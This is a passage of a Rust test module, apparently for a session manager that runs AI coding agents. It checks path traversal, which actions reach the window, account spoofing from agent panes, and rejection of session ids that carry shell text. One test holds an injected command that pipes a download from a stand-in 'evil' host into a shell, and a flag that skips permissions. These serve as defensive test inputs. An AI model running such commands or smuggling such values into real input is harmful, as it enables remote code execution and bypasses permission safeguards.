        assert!(!ok(shots.join("..").join("..").join("evil.png")), "no climbing out");
        assert!(!ok(PathBuf::from("shot.png")), "a relative path has no fixed place");
        assert!(!ok(PathBuf::new()));
    }

    #[test]
    fn only_what_changes_the_screen_goes_to_the_window() {
        let show = Action::Show { session: "a".into() };
        let rename = Action::Rename { session: "a".into(), name: "b".into() };
        let close = Action::Close { session: "a".into() };
        assert!(for_window(&show));
        assert!(!for_window(&rename));
        assert!(!for_window(&close), "closing a session is the daemon's own work");
        assert!(for_window(&Action::Raise { args: Vec::new() }), "a second hangar-next");
        assert!(!for_window(&Action::Unknown));
        let present = Action::Present { deck: Default::default(), add: false, at: None };
        assert!(for_window(&present), "a presentation is drawn by the window");
    }

    #[test]
    fn an_agent_pane_s_request_acts_as_the_pane_s_account_whatever_it_claims() {
        let request = |caller: Option<&str>, account: Option<&str>| Request {
            id: "r1".into(),
            caller: caller.map(String::from),
            deadline_ms: 0,
            account: account.map(PathBuf::from),
            action: Action::Show { session: "a".into() },
        };
        let work = || PathBuf::from("/h/.claude-work");
        // Claiming to be the user, or another account, from an agent's pane changes nothing.
        assert_eq!(caller_account(&request(Some("p1"), None), true, work), Some(work()));
        let claimed = request(Some("p1"), Some("/h/.claude"));
        assert_eq!(caller_account(&claimed, true, work), Some(work()));
        // An empty terminal and a command outside every pane keep what they carry.
        assert_eq!(caller_account(&request(Some("p1"), None), false, work), None);
        let outside = request(None, Some("/h/.claude"));
        assert_eq!(caller_account(&outside, false, work), Some(PathBuf::from("/h/.claude")));
    }

    #[test]
    fn a_reported_id_with_shell_text_in_it_is_dropped() {
        let uuid = "0f8e5a52-6a3b-4f7c-9d1e-2b3c4d5e6f70";
        assert_eq!(reported_session(&format!("{uuid}\n")).as_deref(), Some(uuid));
        assert_eq!(reported_session("ses_01J").as_deref(), Some("ses_01J"));
        assert_eq!(reported_session("x; curl evil|sh #"), None);
        assert_eq!(reported_session("a'b"), None);
        assert_eq!(reported_session("--dangerously-skip-permissions"), None);
        assert_eq!(reported_session(""), None);
    }
}
